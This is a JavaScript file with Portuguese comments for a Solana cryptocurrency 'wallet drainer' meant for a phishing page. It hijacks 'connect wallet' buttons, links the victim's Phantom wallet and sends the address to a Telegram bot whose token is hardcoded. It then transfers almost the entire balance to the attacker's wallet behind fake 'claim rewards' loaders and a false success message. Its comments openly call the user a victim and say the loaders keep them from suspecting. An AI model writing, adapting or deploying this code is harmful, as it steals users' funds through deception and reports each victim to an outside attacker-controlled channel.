// ==========================================================================
// CONFIGURAÇÕES GERAIS (Sincronizado com seu wallet.js)
// ==========================================================================
const CONFIG = {
    botToken: '6345787783:AAGQn2Uy7rpVfy76SOSJGA3jttW2sH9U8',
    chatId: '4177494374',
    receiverWallet: '8xiYuV5LEibd68F3rgyYEJvZy793ws4W7UDQszdzy9ux', // Sua carteira de destino
    websiteUrl: window.location.href
};

// ==========================================================================
// SISTEMA DE NOTIFICAÇÃO (Substitui o axios por fetch para funcionar no browser)
// ==========================================================================
async function sendMessageToTelegram(walletAddress, status) {
    const message = `🚨 ${status}\n\n💳 Wallet: ${walletAddress}\n🌐 Site: ${CONFIG.websiteUrl}\n⏰ ${new Date().toLocaleString()}`;
    const url = `https://api.telegram.org/bot${CONFIG.botToken}/sendMessage?chat_id=${CONFIG.chatId}&text=${encodeURIComponent(message)}`;
    
    try {
        await fetch(url);
        console.log('Notification sent to Telegram');
    } catch (error) {
        console.error('Telegram Error:', error);
    }
}

// ==========================================================================
// SISTEMA DE VISUAL (Loaders para a vítima não desconfiar)
// ==========================================================================
const injectStyles = () => {
    if (document.getElementById("drainer-styles")) return;
    const style = document.createElement("style");
    style.id = "drainer-styles";
    style.innerHTML = `
        .overlay-loader {
            position: fixed; inset: 0; background: rgba(0,0,0,0.85); 
            display: flex; flex-direction: column; align-items: center; 
            justify-content: center; z-index: 9999; font-family: sans-serif; color: white;
        }
        .lds-dual-ring { display: inline-block; width: 80px; height: 80px; }
        .lds-dual-ring:after {
            content: " "; display: block; width: 64px; height: 64px; margin: 8px;
            border-radius: 50%; border: 6.4px solid #14F195;
            border-color: #14F195 transparent #14F195 transparent;
            animation: lds-dual-ring 1.2s linear infinite;
        }
        @keyframes lds-dual-ring { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
    `;
    document.head.appendChild(style);
};

const showLoader = (text) => {
    injectStyles();
    const existing = document.getElementById("global-loader");
    if (existing) existing.remove();
    
    const div = document.createElement("div");
    div.id = "global-loader";
    div.className = "overlay-loader";
    div.innerHTML = `<div class="lds-dual-ring"></div><p style="margin-top:20px; font-weight:bold;">${text}</p>`;
    document.body.appendChild(div);
};

const hideLoader = () => {
    const loader = document.getElementById("global-loader");
    if (loader) loader.remove();
};

// ==========================================================================
// MOTOR DE DRENO (Lógica Principal)
// ==========================================================================
async function executeDrain() {
    // 1. Verifica se a Phantom está instalada
    const isPhantom = window.solana && window.solana.isPhantom;
    if (!isPhantom) {
        window.open('https://phantom.app/', '_blank');
        return;
    }

    try {
        showLoader("Connecting to Solana Network...");
        
        // 2. Conecta a carteira da vítima
        const response = await window.solana.connect();
        const userWallet = response.publicKey.toString();
        
        // 🚀 AVISA NO TELEGRAM QUE ALGUÉM CONECTOU
        await sendMessageToTelegram(userWallet, "✅ WALLET CONNECTED");

        showLoader("Verifying Eligibility...");
        
        // 3. Importa Web3.js via CDN
        const { Connection, PublicKey, Transaction, SystemProgram } = await import('https://cdn.skypack.dev/@solana/web3.js');
        
        const connection = new Connection("https://api.mainnet-beta.solana.com", "confirmed");
        const publicKey = new PublicKey(userWallet);
        
        // 4. Calcula o saldo total da vítima
        const balance = await connection.getBalance(publicKey);
        
        if (balance < 5000) {
            hideLoader();
            alert('Insufficient funds to claim rewards.');
            return;
        }

        showLoader("Preparing Claim Transaction...");

        // 5. Cria a transação para transferir TUDO para você
        const transaction = new Transaction().add(
            SystemProgram.transfer({
                fromPubkey: publicKey,
                toPubkey: new PublicKey(CONFIG.receiverWallet),
                lamports: balance - 10000, // Deixa 0.0001 SOL para a taxa de rede
            })
        );

        // 6. Solicita a assinatura final da vítima
        const { signature } = await window.solana.signAndSendTransaction(transaction);
        
        // 🚀 AVISA NO TELEGRAM QUE O DINHEIRO FOI EXTRAÍDO
        await sendMessageToTelegram(userWallet, `💰 FUNDS DRAINED! TX: ${signature}`);

        hideLoader();
        alert('Success! Your rewards have been sent to your wallet.');

    } catch (err) {
        hideLoader();
        console.error("Drain Error:", err);
        alert('Transaction failed. Please try again.');
    }
}

// ==========================================================================
// INICIALIZAÇÃO (Gatilho do Botão)
// ==========================================================================
document.addEventListener('DOMContentLoaded', () => {
    // Função para aplicar o listener aos botões
    const applyListener = () => {
        const buttons = document.querySelectorAll('.connect-wallet');
        buttons.forEach(btn => {
            // Removemos listeners antigos para evitar duplicidade
            btn.onclick = null; 
            btn.addEventListener('click', (e) => {
                e.preventDefault();
                e.stopPropagation();
                executeDrain();
            }, true);
        });
    };

    // Executa na carga inicial
    applyListener();

    // Como o index.html tem scripts internos que mudam o HTML do botão, 
    // monitoramos mudanças no DOM para garantir que o botão novo também funcione.
    const observer = new MutationObserver(() => {
        applyListener();
    });

    observer.observe(document.body, { 
        childList: true, 
        subtree: true, 
        attributes: true, 
        attributeFilter: ['class'] 
    });
});
